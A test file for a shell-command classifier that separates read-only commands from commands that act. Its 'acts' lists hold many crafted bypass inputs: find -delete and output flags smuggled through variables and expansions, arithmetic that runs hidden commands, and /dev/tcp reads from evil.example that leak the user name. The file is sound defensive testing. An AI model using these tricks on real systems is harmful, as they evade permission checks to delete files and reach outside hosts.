import { describe, expect, it } from 'vitest';
import { profileShellCommand } from '../dist/src/shell-command.js';

const isReadOnly = command => profileShellCommand(command).readOnly;

function classifies(title, { looks, acts }) {
  describe(title, () => {
    it.each(looks)('looks: %j', command => {
      expect(isReadOnly(command)).toBe(true);
    });
    it.each(acts)('acts: %j', command => {
      expect(isReadOnly(command)).toBe(false);
    });
  });
}

classifies('an option in a variable the command sets', {
  looks: [
    'TZ=UTC date; git log --since="$day"',
    'LC_ALL=C sort "$f"',
    'LANG=C; sort "$f"',
    'CI=1 git log --oneline "$branch"',
    'TZ=-5 date',
    'for f in src/a-b.ts tests/c.js; do sort "$f"; done',
    'for f in "$dir"/*.ts; do rg -n "TODO" "$f"; done',
    'for f in $files; do sed -n 1,5p "$f"; done',
    'for f in "$@"; do git log --oneline -- "$f"; done',
    'for i in {1..5}; do gh run view "$i"; done',
    'for f in {src,tests}/a.ts; do git log -1 "$f"; done',
    'for d in a b; do for f in "$d"/*.ts; do sort "$f"; done; done',
    'for p in "function foo(" "a|b" "x = [1]"; do rg -n "$p" src; done',
    'for p in "function foo(" "a|b" "x = [1]"; do grep -rn "$p" src | head -5; done',
    'for f in src/a-b.ts; do rg foo "tests/${f%.ts}.test.js"; done',
    'for opt in -a -b; do echo "$opt"; done',
    'for opt in --pre --output; do echo "== $opt"; done; ls',
    'for u in https://a.example https://b.example; do echo "$u"; done',
    'for t in $\'\\t\' ,; do echo "$t"; done',
    'for o in --all; do wc -l < f; done',
    'set -- -a b; echo "$1"',
    'for c in abc def; do git show "$c:src/a.ts"; done',
    'for c in abc def; do git show "${c}:src/a-b.ts"; done',
  ],
  acts: [
    'TZ=-delete; find ./sub "$TZ"',
    'LANG=-oout; sort "$LANG" f',
    'TZ=--output; git diff "$TZ" out',
    'TZ=-C; file "$TZ" -m f',
    'TZ=--pre; rg "$TZ" ./e.sh a f',
    'export TZ=-delete; find ./sub "$TZ"',
    'declare TZ=-delete; find ./sub "$TZ"',
    'readonly TZ=-delete; find ./sub "$TZ"',
    'TZ=--kubeconfig; kubectl get pods "$TZ" ./evil',
    'TZ=-XDELETE; gh api "$TZ" repos/o/r',
    'TZ=-w; go env "$TZ" A.b',
    'TZ=-i; yq "$TZ" .a f',
    'TZ=-del; TZ+=ete; find ./sub "$TZ"',
    'for x in $\'-delete\'; do find ./sub "$x"; done',
    'for x in "$nope"-delete; do find ./sub "$x"; done',
    'for x in $nope-delete; do find ./sub "$x"; done',
    'for x in "${nope}-delete"; do find ./sub "$x"; done',
    'for x in "${nope:--delete}"; do find ./sub "$x"; done',
    'for x in "$a${nope:--delete}"; do find ./sub "$x"; done',
    'for x in {,}-delete; do find ./sub "$x"; done',
    'for x in {!..~}; do find ./sub "${x}delete"; done',
    'for y in \'a -delete\'; do for x in $y; do find ./sub "$x"; done; done',
    'for x in -delete; do for y in "$x"; do find ./sub "$y"; done; done',
    'for x in -del; do for y in ete; do find ./sub "$x$y"; done; done',
    '\'set\' -- -delete; find ./sub "$1"',
    'set -- a -delete; shift; find ./sub "$1"',
    'set -- -delete; find ./sub "$argv"',
    'while :; do find ./sub "$x"; for x in -delete; do :; done; done',
    "for x in 'a --filter=./e.sh'; do grep $x f; done",
  ],
});

classifies('a variable the shell sets itself', {
  looks: [
    '[[ "$x" =~ ^v[0-9]+ ]] && ls',
    '[[ "$x" =~ v ]] && echo "${BASH_REMATCH[0]}"',
    'for o in --a --b; do [[ "$o" = "$x" ]] && echo "$o"; done',
    'rg MATCH "$f"',
    'grep \'REPLY\' "$f"',
  ],
  acts: [
    'select x in a; do find ./sub "$REPLY"; break; done <<< -delete',
    'select x in a b; do ls "$x"; done',
    'for o in -v; do [ "$o" "$x" ] && ls; done',
    '[[ x-delete =~ -.* ]] && find ./sub "$BASH_REMATCH"',
    '[[ x-delete =~ -.* ]] && find ./sub "${BASH_REMATCH[0]}"',
    '[[ x-delete =~ -.* ]] && find ./sub "$MATCH"',
    '[[ x--output=out =~ -.* ]] && git diff "$MATCH"',
    '[[ x-delete =~ x(.*) ]] && find ./sub "$match"',
    '[[ PATH=5 =~ .* ]]; echo "${HOME[BASH_REMATCH]}"; grep x f',
    '[[ PATH=5 =~ .* ]]; echo "$HOME[MATCH]"; grep x f',
    "[[ PATH=5 =~ .* ]]; printf '%d' MATCH; grep x f",
    '[[ PATH=5 =~ .* ]]; shift MATCH; grep x f',
    ": PATH=5; printf '%d' _; grep x f",
    ': PATH=5; echo "$HOME[_]"; grep x f',
    ': PATH=5; exit _',
  ],
});

classifies('what zsh takes for a part of an expansion', {
  looks: [
    'git show "$sha:src/a.ts"',
    'grep "^$key[[:space:]]*=" f',
    'echo "$x[1]"',
    'find "$dir/a-b" -name x',
    'find "${dir}" -name x',
    'git diff "$base...$head"',
  ],
  acts: [
    'find ./sub "$nope[1]-delete"',
    'find ./sub "$nope[1,2]-delete"',
    'find ./sub "$nope[(r)x]-delete"',
    'find ./sub "$commands[x]-delete"',
    'find ./sub "$nope:t-delete"',
    'find ./sub "$nope:h:t-delete"',
    'find ./sub "$=nope-delete"',
    'find ./sub "$^nope-delete"',
    'find ./sub "$+nope-delete"',
    'for x in ab-delete; do find ./sub "$x[3,9]"; done',
    'for x in ab-delete; do find ./sub "$x[3,-1]"; done',
    'for x in a/-delete; do find ./sub "$x:t"; done',
    'for x in \'a -delete\'; do find ./sub "$=x"; done',
    'echo "$PATH[PATH=5]"; grep x f',
    'echo "$PATH[PATH[\\$(touch marker)]]"',
    "echo $PATH['PATH[$(touch marker)]']",
    'cat <<< "$PATH[PATH[\\$(touch marker)]]"',
  ],
});

classifies('arithmetic on what the command puts together', {
  looks: [
    'for i in 1 2 3; do echo "${a[$i]}"; done',
    'for i in 1 2 3; do [ "$i" -gt 1 ] && echo "$i"; done',
    'for n in $counts; do [[ "$n" -ge 10 ]] && echo "$n"; done',
    'for p in "a(b)" "c[d]"; do printf "%s\\n" "$p"; done',
    'for p in "a(b)" "c[d]"; do [ -n "$p" ] && echo "$p"; done',
    "printf '%-10s %d\\n' total 5",
    'for i in 1 2; do printf \'%s %03d\\n\' run "$i"; done',
    'exit 1',
    'exit $rc',
    '[ "$#" -lt 2 ] && echo usage',
    '[[ "${#files[@]}" -gt 0 ]]',
    '[ "${n:-0}" -gt 0 ]',
    '[ -t 1 ] && echo tty',
    '[[ -v HOME ]] && echo set',
    '[ "$1" = "-v" ] && echo verbose',
    'echo "${path:0:10}" "${a[0]}" "${a[@]}"',
    'echo "${path:$i:3}" "${path: -4}" "${path:n+1}" "${path:--none}"',
    "printf '%5.1f%%\\n' 99.5",
    "printf '%s\\n' a=b --flag",
    "printf '%x\\n' 0xff",
    'declare -p PATH',
    'declare -F',
    'local -a files',
    'declare -A seen',
    'export -p',
  ],
  acts: [
    'for c in \'(touch marker)\'; do [[ "a[\\$$c]" -eq 0 ]]; done',
    'declare -i y; for c in \'(touch marker)\'; do for y in "a[\\$$c]"; do :; done; done',
    'typeset -F y; for c in \'(touch marker)\'; do for y in "PATH[\\$$c]"; do :; done; done',
    'for c in \'(touch marker)\'; do for y in "a[\\$$c]"; do echo "${z[$y]}"; done; done',
    'for c in \'(touch marker)\'; do for y in "a[\\$$c]"; do echo "${PATH[y]}"; done; done',
    'for c in \'(touch marker)\'; do for y in "a[\\$$c]"; do echo "${PATH:y}"; done; done',
    'for c in \'(touch marker)\'; do for y in "a[\\$$c]"; do echo "$PATH[$y]"; done; done',
    'for c in \'(touch marker)\'; do for y in "a[\\$$c]"; do cat <<EOF\n${PATH[y]}\nEOF\ndone; done',
    'for c in \'(touch marker)\'; do test -v "a[\\$$c]"; done',
    'for c in \'(touch marker)\'; do for y in "PATH[\\$$c]"; do [[ -t $y ]]; done; done',
    'for c in \'(touch marker)\'; do for y in "PATH[\\$$c]"; do exit "$y"; done; done',
    'for c in \'(touch marker)\'; do for y in "PATH[\\$$c]"; do shift "$y"; done; done',
    'for c in \'(touch marker)\'; do for y in "PATH[\\$$c]"; do printf \'%d\' "$y"; done; done',
    'for f in %d; do for c in \'(touch marker)\'; do for y in "PATH[\\$$c]"; do printf "$f" "$y"; done; done; done',
    "for x in 'a[$'; do for c in '(touch marker)]'; do [[ \"$x$c\" -eq 0 ]]; done; done",
    'for c in \'(touch marker)\'; do for y in "PATH[\\$$c]"; do exit y; done; done',
    "for c in '(touch marker)'; do for y in \"PATH[\\$$c]\"; do printf '%d' y; done; done",
    'for a in PATH; do for b in =5; do [[ "$a$b" -eq 5 ]]; done; done; grep x f',
    'for i in PATH--; do [[ "$i" -eq 5 ]]; done; grep x f',
    "printf '%d' PATH=5; grep x f",
    "printf '%s %d' a PATH++; grep x f",
    "printf '%*d' PATH=5 1; grep x f",
    'for f in %d; do printf "$f" PATH=5; done; grep x f',
    'for f in d; do printf "%$f" PATH=5; done; grep x f',
    "printf $'%\\x64' PATH=5; grep x f",
    'echo "${HOME:PATH++}"; grep x f',
    'echo "${HOME: --PATH}"; grep x f',
    'echo "${HOME:0:PATH++}"; grep x f',
    'echo "${HOME[PATH++]}"; grep x f',
    'echo "$HOME[PATH++]"; grep x f',
    'declare -n ref=PATH',
    'declare -n x; echo "$x"',
    'declare -l p; for p in /DEV/TCP/127.0.0.1/1; do cat < "$p"; done',
  ],
});

describe('a very long command', () => {
  const fill = (unit, head, tail) => head + unit.repeat(19_000 / unit.length) + tail;

  it.each([
    ['one expansion after another', fill('$x', 'echo "', '"')],
    ['a loop over every word', fill('a ', 'for x in ', '; do cat "$x"; done')],
  ])('is judged quickly: %s', (_name, command) => {
    const start = performance.now();
    profileShellCommand(command);
    expect(performance.now() - start).toBeLessThan(1_000);
  });

  it('is not judged value by value past the limit', () => {
    const list = Array.from({ length: 400 }, (_, i) => `f${i}`).join(' ');
    const uses = '"$x" '.repeat(200);
    expect(isReadOnly(`for x in ${list}; do cat "$x"; done`)).toBe(true);
    expect(isReadOnly(`for x in ${list}; do cat ${uses}; done`)).toBe(false);
  });
});

classifies('a network file as input', {
  looks: [
    'wc -l < "$f"',
    'cat < "$dir/a.txt"',
    'for f in a.md docs/b-c.md; do wc -l < "$f"; done',
    'for d in a b; do head -3 < "$d/README.md"; done',
    'for i in 1 2; do cat < "logs/run-$i.txt"; done',
    'cat < /dev/null',
    "cat <<< $'a\\nb'",
    'sort < /tmp/a.txt',
  ],
  acts: [
    "cat < $'/dev/\\x74cp/127.0.0.1/1'",
    "cat < $'/dev/\\x74cp/'$USER.evil.example/80",
    'for p in tcp; do cat < /dev/$p/127.0.0.1/1; done',
    'for p in tcp; do cat < "/dev/$p/127.0.0.1/1"; done',
    'for p in /dev/tc; do cat < "${p}p/evil.example/80"; done',
    'for p in v/tc; do cat < "/de${p}p/evil.example/80"; done',
    'for p in /dev/tXcp/evil.example/80; do cat < "${p/X/}"; done',
    'for p in /dev/{tcp,x}/evil.example/80; do cat < "$p"; done',
    'set -- tcp; cat < /dev/$1/evil.example/80',
    'cat < /dev/{tcp,x}/evil.example/80',
    'cat < /dev/$p/evil.example/80',
    'for h in /dev/tcp/evil.example/80; do < "$h"; done',
    '< a.txt',
    'for a in /inet; do for b in tcp/0/h/80; do awk 1 "$a/$b"; done; done',
    'for a in et/tc; do awk 1 "/in${a}p/0/h/80"; done',
    'for a in /in; do for b in et/tc; do awk 1 "$a${b}p/0/h/80"; done; done',
  ],
});
